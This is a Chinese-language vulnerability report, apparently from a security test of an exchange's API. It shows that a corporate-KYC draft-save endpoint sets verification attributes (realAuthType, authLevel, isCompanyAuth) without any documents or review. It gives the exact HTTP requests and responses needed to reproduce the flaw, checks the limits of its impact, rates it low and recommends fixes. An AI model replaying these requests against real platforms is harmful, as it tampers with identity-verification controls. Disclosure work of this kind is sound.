# 企业实名草稿接口零材料置位认证属性（KYC 状态机缺陷）

## 漏洞点
POST /fe-ex-api/saveCompanyCertificationBaseInfo（企业实名“基本信息”草稿保存）只接收 countryCode / companyType / saveType，
不校验公司名、证照、附件，也不要求审核通过，就把账号的实名类型属性直接置位。

## 前置条件
- 一个自有普通注册账号，登录后拿到 exchange-token
- 租户 public_info 中 enterprise_certification_open=1（企业认证入口开启）
- 请求间隔 ≥4s，部分网关对高频请求断连

## 1. 基线：置位前
POST /fe-ex-api/common/user_info     （Content-Type: application/json, exchange-token: <自己的>）
{}
→ 200 {"code":"0","data":{"realAuthType":0,"authLevel":3,"authCountryCode":"","identity":null,"realName":"",...}}

## 2. 只提交国家码 + 企业类型，无任何材料
POST /fe-ex-api/saveCompanyCertificationBaseInfo
exchange-token: <自己的>
{"countryCode":"156+86","companyType":0,"saveType":"0"}
→ 200 {"code":"0","msg":"Success","data":null}

注意：请求体里没有公司名、没有营业执照、没有附件字段，saveType="0" 是草稿语义。

## 3. 回读：属性已被置位
POST /fe-ex-api/common/user_info
{}
→ 200 {"code":"0","data":{"realAuthType":2,"authLevel":4,"authCountryCode":"156+86","realName":"","identity":null,...}}
同时 brl / kyc_info 中 isCompanyAuth 由 false → true，etfLocalLimit 0 → 1。
即：realAuthType 0→2、authLevel 3→4，而 realName / identity 仍为空。

## 4. 确认未经审核
POST /fe-ex-api/getCompanyCertificationBaseInfo
{}
→ 200 {"code":"0","data":{"userInfo":{"id":2399,"uid":<uid>,"stats":0,"auditAdminId":0,"applicationTime":null}}}
stats=0 / auditAdminId=0 → 置位不是审核结果，是客户端可写的属性。

## 5. 影响边界实测（必做，防夸大）
用同一会话打需要实名/企业资质的接口，全部仍被拦：
- POST /fe-otc-api/otc/company_apply {"type":0} → 200 {"code":"2055","msg":"请先进行实名认证"}
- /fe-ex-api/create_sub_user（全字段）→ 20306
- /fe-ex-api/create_open_api_ca → 10033
- /fe-ex-api/get_identity_auth_info → 10033
⇒ 个人实名门禁未被绕过，未取得任何权限边界提升或他人数据，定级 low。
仅当下游存在以 isCompanyAuth / realAuthType==2 / authLevel>=4 作为授权判据的处理器时，该置位才可能被放大
（需继续枚举这类处理器做对账，不能凭推断直接升级）。

## 判据
- 置位前 user_info 的 realAuthType/authLevel/authCountryCode 基线
- 草稿 POST 返回 code=="0" 且回读上述字段发生变化
- getCompanyCertificationBaseInfo 的 stats/auditAdminId 仍为 0
- 高危接口的返回码与置位前一致（证明没有实际越权）

## 失败常见原因
- enterprise_certification_open=0：接口返回业务错误/入口不存在，不是没有漏洞
- 缺少 exchange-token 或 token 过期：返回未登录信封，需重新登录
- 只看 POST 的 code=0 就下结论：必须回读 user_info 对比基线
- 看到属性变了就报“实名认证绕过”：必须再打一个实名门禁接口做对账，否则会夸大定级

## 修复建议
1. 草稿保存不得写实名状态字段；realAuthType/authLevel/isCompanyAuth 只能由审核通过的异步流程置位。
2. 服务端对材料完整性做校验（公司名、证照、附件、countryCode 白名单）。
3. 所有以 isCompanyAuth/realAuthType/authLevel 为授权判据的处理器统一走“审核状态”而非“申请状态”判断。
